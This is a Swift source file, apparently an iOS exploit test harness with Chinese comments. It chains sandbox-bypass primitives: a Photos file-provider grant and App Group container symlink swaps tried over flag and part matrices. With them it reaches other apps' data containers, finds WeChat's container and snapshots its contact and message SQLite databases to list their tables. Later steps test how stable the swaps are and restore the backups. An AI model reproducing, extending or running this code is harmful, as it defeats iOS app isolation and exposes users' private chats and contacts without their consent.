import Foundation
import SQLite3

// MARK: - 日志收集（hd_set_logger 的回调来自后台线程）

final class LineSink: @unchecked Sendable {
    private let lock = NSLock()
    private var buf: [String] = []
    func append(_ s: String) { lock.lock(); buf.append(s); lock.unlock() }
    func drain() -> [String] { lock.lock(); defer { lock.unlock() }; let b = buf; buf.removeAll(); return b }
}

let hdSink = LineSink()

// MARK: - 跨步骤状态

final class SpikeState: @unchecked Sendable {
    static let shared = SpikeState()
    private let lock = NSLock()
    private var _wechat: String?
    private var _spare: String?
    private var _parentReady = false
    private var _bestSwap: (group: String, target: String, part: UInt64, flags: UInt64)?

    var wechat: String? { get { lock.lock(); defer { lock.unlock() }; return _wechat } set { lock.lock(); _wechat = newValue; lock.unlock() } }
    var spare: String? { get { lock.lock(); defer { lock.unlock() }; return _spare } set { lock.lock(); _spare = newValue; lock.unlock() } }
    var parentReady: Bool { get { lock.lock(); defer { lock.unlock() }; return _parentReady } set { lock.lock(); _parentReady = newValue; lock.unlock() } }
    var bestSwap: (String, String, UInt64, UInt64)? { get { lock.lock(); defer { lock.unlock() }; return _bestSwap } set { lock.lock(); _bestSwap = newValue; lock.unlock() } }
}

private let appGroupParent = "/private/var/mobile/Containers/Shared/AppGroup"
private let dataAppRoot = "/private/var/mobile/Containers/Data/Application"

private func asDict(_ v: Any?) -> [String: Any] { v as? [String: Any] ?? [:] }
private func str(_ d: [String: Any], _ k: String) -> String { d[k] as? String ?? "" }
private func flag(_ d: [String: Any], _ k: String) -> Bool { (d[k] as? NSNumber)?.boolValue ?? (d[k] as? Bool ?? false) }

private func listNames(_ path: String, limit: Int = 40) -> [String] {
    guard let d = opendir(path) else { return [] }
    defer { closedir(d) }
    var out: [String] = []
    while let e = readdir(d) {
        let n = withUnsafePointer(to: e.pointee.d_name) { p in
            p.withMemoryRebound(to: CChar.self, capacity: 256) { String(cString: $0) }
        }
        if n == "." || n == ".." || n.isEmpty { continue }
        out.append(n)
        if out.count >= limit { break }
    }
    return out.sorted()
}

private func isDir(_ p: String) -> Bool {
    var st = stat()
    return stat(p, &st) == 0 && (st.st_mode & S_IFMT) == S_IFDIR
}

/// 在 root 下深度 <= maxDepth 找文件名 filename，返回所在目录。
private func findFile(named filename: String, under root: String, maxDepth: Int, budget: inout Int) -> [String] {
    var hits: [String] = []
    func walk(_ dir: String, _ depth: Int) {
        guard depth <= maxDepth, budget > 0 else { return }
        for name in listNames(dir, limit: 400) {
            budget -= 1
            if budget <= 0 { return }
            let full = (dir as NSString).appendingPathComponent(name)
            if name == filename { hits.append(dir); continue }
            if isDir(full) {
                if name == "Img" || name == "mmexpt" { continue }   // 大数据目录跳过
                walk(full, depth + 1)
            }
        }
    }
    walk(root, 0)
    return hits
}

/// 把目录里特定前缀的 sqlite 文件连同 -wal/-shm 复制到 tmp 再只读打开。
private func snapshotAndListTables(dir: String, file: String) -> [String] {
    var lines: [String] = []
    let fm = FileManager.default
    let tmp = fm.temporaryDirectory.appendingPathComponent("SpikeSnapshot-\(UUID().uuidString)")
    do { try fm.createDirectory(at: tmp, withIntermediateDirectories: true) } catch {
        return ["创建临时目录失败: \(error.localizedDescription)"]
    }
    defer { try? fm.removeItem(at: tmp) }
    let names = listNames(dir, limit: 500).filter { $0 == file || $0.hasPrefix(file + "-") }
    for n in names {
        do { try fm.copyItem(atPath: (dir as NSString).appendingPathComponent(n), toPath: tmp.appendingPathComponent(n).path) } catch {
            lines.append("复制 \(n) 失败: \(error.localizedDescription)")
        }
    }
    let copy = tmp.appendingPathComponent(file).path
    var db: OpaquePointer?
    if sqlite3_open_v2(copy, &db, SQLITE_OPEN_READONLY, nil) != SQLITE_OK {
        lines.append("sqlite 打开失败: \(String(cString: sqlite3_errmsg(db)))")
        if db != nil { sqlite3_close(db) }
        return lines
    }
    defer { sqlite3_close(db) }
    var stmt: OpaquePointer?
    if sqlite3_prepare_v2(db, "SELECT name FROM sqlite_master WHERE type='table' ORDER BY name", -1, &stmt, nil) == SQLITE_OK {
        var tables: [String] = []
        while sqlite3_step(stmt) == SQLITE_ROW {
            if let c = sqlite3_column_text(stmt, 0) { tables.append(String(cString: c)) }
        }
        sqlite3_finalize(stmt)
        lines.append("\(file) 表(\(tables.count)): \(tables.joined(separator: ", "))")
    } else {
        lines.append("查询表名失败: \(String(cString: sqlite3_errmsg(db)))")
    }
    return lines
}

// MARK: - 各步骤

enum Harness {

    static func installLogger() {
        hd_set_logger { line in hdSink.append(line ?? "") }
    }

    /// 步骤 1：连接、身份、签名 Group、备用组选择、父目录写权限。
    static func basic() -> [String] {
        var out: [String] = []
        installLogger()
        let c = asDict(hd_connect())
        out.append("hd_connect: ok=\(flag(c, "ok")) protocolReal=\(flag(c, "protocolReal")) control=\(str(c, "control")) error=\(str(c, "error"))")

        let id = asDict(hd_identity())
        out.append("hd_identity: bundle=\(str(id, "bundleID")) os=\(str(id, "os")) build=\(str(id, "build")) uid=\(str(id, "uid")) machine=\(str(id, "machine"))")

        let groups = ss_signed_groups()
        out.append("签名 App Group(\(groups.count)): \(groups.joined(separator: ", "))")
        var spare: String?
        for g in groups {
            let container = ss_group_container(g) ?? "-"
            let prot = ss_group_protected(g)
            let empty = ss_group_is_empty(g)
            let st = asDict(ss_backup_state(g))
            out.append(" — \(g)\n     container=\(container)\n     protected=\(prot) empty=\(empty) containerIsSymlink=\(flag(st, "containerIsSymlink")) backupExists=\(flag(st, "backupExists")) tempFiles=\(st["tempFiles"] ?? [])")
            if !prot && empty && spare == nil { spare = g }
        }
        SpikeState.shared.spare = spare
        out.append("选定备用组: \(spare ?? "无（无受保护且为空的组）")")

        // 父目录写权限：PhotosFileProvider 路线
        let g = asDict(hd_photos_grant(appGroupParent))
        let gok = flag(g, "ok")
        let wok = access(appGroupParent, W_OK) == 0
        SpikeState.shared.parentReady = gok && wok
        out.append("parent grant: ok=\(gok) url=\(str(g, "url")) tokenClass=\(str(g, "tokenClass")) urlMatches=\(flag(g, "urlMatches")) afterOpenError=\(g["afterOpenError"] ?? "?") error=\(str(g, "error")) W_OK=\(wok)")

        let stale = ss_stale_temp_files()
        out.append("父目录残留临时链接: \(stale)")
        return out
    }

    /// 步骤 2：用 PhotosFileProvider 路线授权 Data/Application，读 metadata plist 找微信。
    static func discoverWeChat() -> [String] {
        var out: [String] = []
        let g = asDict(hd_photos_grant(dataAppRoot))
        out.append("hd_photos_grant(Data/Application): ok=\(flag(g, "ok")) url=\(str(g, "url")) token=\(str(g, "tokenClass")) error=\(str(g, "error"))")
        guard flag(g, "ok") else { return out + ["→ Data/Application 授权失败，无法枚举容器。"] }

        let uuids = listNames(dataAppRoot, limit: 500).filter { isDir((dataAppRoot as NSString).appendingPathComponent($0)) }
        out.append("Data/Application 下容器数: \(uuids.count)")

        var matches: [String] = []
        for uuid in uuids {
            let dir = (dataAppRoot as NSString).appendingPathComponent(uuid)
            let meta = dir + "/.com.apple.mobile_container_manager.metadata.plist"
            var identifier = "?"
            let rd = asDict(hd_read(meta, 0, 65536))
            if let data = rd["data"] as? Data, !data.isEmpty,
               let pl = try? PropertyListSerialization.propertyList(from: data, options: [], format: nil) as? [String: Any],
               let ident = pl["MCMMetadataIdentifier"] as? String {
                identifier = ident
            } else {
                identifier = "(plist 读不到 errno=\(rd["errnoValue"] ?? "?"))"
            }
            // 兜底：metadata 读不到时看内容特征
            var hint = ""
            if identifier.hasPrefix("com.tencent.xin") || identifier == "?" || identifier.hasPrefix("(plist") {
                let docs = dir + "/Documents"
                let names = listNames(docs, limit: 12)
                if names.contains("mmdatastorage") || isDir(dir + "/Library/WechatPrivate") {
                    hint = " [微信特征]"
                }
            }
            if identifier.hasPrefix("com.tencent.xin") || hint.contains("微信特征") {
                matches.append(dir)
                out.append("★ \(identifier) @ \(uuid)\(hint)")
            } else {
                out.append("  \(identifier) @ \(uuid.prefix(8))…")
            }
        }
        out.append("匹配到微信容器: \(matches.count)")
        if let first = matches.first { SpikeState.shared.wechat = first }
        return out
    }

    /// 步骤 3：对微信容器授权，列目录，找数据库，快照后读表名。
    static func readWeChat() -> [String] {
        var out: [String] = []
        guard let container = SpikeState.shared.wechat else { return ["尚未发现微信容器，先做步骤 2"] }
        let g = asDict(hd_photos_grant(container))
        out.append("hd_photos_grant(\((container as NSString).lastPathComponent)): ok=\(flag(g, "ok")) url=\(str(g, "url")) token=\(str(g, "tokenClass")) error=\(str(g, "error"))")
        guard flag(g, "ok") else { return out }

        out.append("根目录: \(listNames(container, limit: 30))")
        out.append("Documents: \(listNames(container + "/Documents", limit: 30))")
        out.append("Library: \(listNames(container + "/Library", limit: 30))")
        let wp = container + "/Library/WechatPrivate"
        out.append("Library/WechatPrivate: \(listNames(wp, limit: 30))")
        let caches = container + "/Library/Caches"
        out.append("Library/Caches: \(listNames(caches, limit: 30))")

        var budget = 8000
        var dirs = findFile(named: "WCDB_Contact.sqlite", under: container, maxDepth: 6, budget: &budget)
        if dirs.isEmpty {
            out.append("未找到 WCDB_Contact.sqlite（预算 \(budget)）")
            return out
        }
        out.append("WCDB_Contact.sqlite 所在目录: \(dirs)")
        for dir in dirs {
            out.append(" — \(dir) 条目: \(listNames(dir, limit: 40))")
            out += snapshotAndListTables(dir: dir, file: "WCDB_Contact.sqlite").map { "   " + $0 }
            for f in listNames(dir, limit: 500) where f.hasPrefix("message_") && f.hasSuffix(".sqlite") {
                let p = dir + "/" + f
                var st = stat()
                stat(p, &st)
                let wal = FileManager.default.fileExists(atPath: p + "-wal")
                let shm = FileManager.default.fileExists(atPath: p + "-shm")
                out.append("   消息库 \(f) size=\(st.st_size) wal=\(wal) shm=\(shm)")
                out += snapshotAndListTables(dir: dir, file: f).map { "     " + $0 }
            }
        }
        return out
    }

    /// 步骤 4：swap 目标/part/flags 矩阵。
    static func swapMatrix() -> [String] {
        var out: [String] = []
        guard let group = SpikeState.shared.spare ?? pickSpare() else {
            return ["没有可用备用组（需要：签名里有、非受保护、为空）"]
        }
        SpikeState.shared.spare = group
        guard SpikeState.shared.parentReady else { return ["父目录无写权限：先做步骤 1 的 parent grant"] }
        let targets = [("Application", dataAppRoot), ("WeChat", SpikeState.shared.wechat)].compactMap { t -> (String, String)? in
            if let v = t.1, !v.isEmpty { return (t.0, v) }
            return nil
        }
        let parts: [UInt64] = [0, 1, 2, 3]
        let flagSets: [(String, UInt64)] = [("0xA300000000", 0xA300000000), ("0x8100000000", 0x8100000000)]
        let before = ss_backup_state(group)

        for (label, target) in targets {
            for (fname, flags) in flagSets {
                for part in parts {
                    if fname == "0x8100000000" && part != 3 { continue }
                    let t0 = Date()
                    let r = asDict(ss_swap_grant(group, target, part, flags, 80))
                    let dt = Date().timeIntervalSince(t0)
                    var msg = "[\(label)] part=\(part) flags=\(fname) ok=\(flag(r, "ok")) attempts=\(r["attempts"] ?? "?") 耗时=\(String(format: "%.2fs", dt))"
                    if flag(r, "ok") {
                        let tp = str(r, "tokenPath")
                        msg += " tokenPath=\(tp) class=\(str(r, "tokenClass"))"
                        var st = stat()
                        let exists = stat(tp, &st) == 0
                        let cnt = exists && isDir(tp) ? listNames(tp, limit: 500).count : -1
                        msg += " tokenPathIsDir=\(exists && isDir(tp)) entries=\(cnt)"
                        if let h = (r["handle"] as? NSNumber)?.int64Value { ss_release_handle(h) }
                        out.append(msg)
                        let after = asDict(ss_backup_state(group))
                        out.append("    after: restored=\(!flag(after, "containerIsSymlink") && !flag(after, "backupExists")) containerIsDir=\(flag(after, "containerIsDir")) backupExists=\(flag(after, "backupExists"))")
                        if exists && isDir(tp) {
                            if SpikeState.shared.bestSwap == nil {
                                SpikeState.shared.bestSwap = (group, target, part, flags)
                            }
                        }
                    } else {
                        msg += " error=\(str(r, "error"))"
                        out.append(msg)
                        let after = asDict(ss_backup_state(group))
                        out.append("    after: containerIsDir=\(flag(after, "containerIsDir")) backupExists=\(flag(after, "backupExists")) tempFiles=\(after["tempFiles"] ?? [])")
                    }
                }
            }
            // 每个目标测完检查一遍
            let st = asDict(ss_backup_state(group))
            out.append("— \(label) 结束后容器状态: \(st)")
        }
        let after = ss_backup_state(group)
        out.append("整体: before=\(before)\n        after=\(after)")
        return out
    }

    /// 步骤 5：连续 5 次 swap → 恢复，验证稳定性。
    static func stability() -> [String] {
        var out: [String] = []
        guard let best = SpikeState.shared.bestSwap, let group = SpikeState.shared.spare else {
            return ["先成功跑一次步骤 4（swapMatrix）"]
        }
        let container = ss_group_container(group) ?? ""
        var inode0: UInt64 = 0
        var st = stat()
        if stat(container, &st) == 0 { inode0 = st.st_ino }
        out.append("备用组 \(group) 容器=\(container) 初始 inode=\(inode0)")
        for i in 1...5 {
            let t0 = Date()
            let r = asDict(ss_swap_grant(group, best.1, best.2, best.3, 120))
            let dt = Date().timeIntervalSince(t0)
            var st2 = stat()
            let ino = stat(container, &st2) == 0 ? st2.st_ino : 0
            let ok = flag(r, "ok")
            if ok, let h = (r["handle"] as? NSNumber)?.int64Value { ss_release_handle(h) }
            let s = asDict(ss_backup_state(group))
            let restored = !flag(s, "containerIsSymlink") && !flag(s, "backupExists") && ino == inode0
            out.append("#\(i) ok=\(ok) attempts=\(r["attempts"] ?? "?") 耗时=\(String(format: "%.2fs", dt)) tokenPath=\(str(r, "tokenPath")) inode同=\(ino == inode0) 恢复=\(restored)")
            if !ok { out.append("    error=\(str(r, "error")) log尾=\(r["attemptLog"] ?? [])") }
        }
        return out
    }

    /// 步骤 6：恢复与清理。
    static func recover() -> [String] {
        var out: [String] = []
        for g in ss_signed_groups() {
            let b = ss_restore_backup(g)
            out.append("ss_restore_backup(\(g)) = \(b)")
            out.append("  state: \(ss_backup_state(g))")
        }
        out.append("ss_cleanup_temp_files = \(ss_cleanup_temp_files())")
        out.append("残留临时链接: \(ss_stale_temp_files())")
        return out
    }

    static func pickSpare() -> String? {
        for g in ss_signed_groups() where !ss_group_protected(g) && ss_group_is_empty(g) { return g }
        return nil
    }

    static func drainHotd0gLog() -> [String] { hdSink.drain() }
}
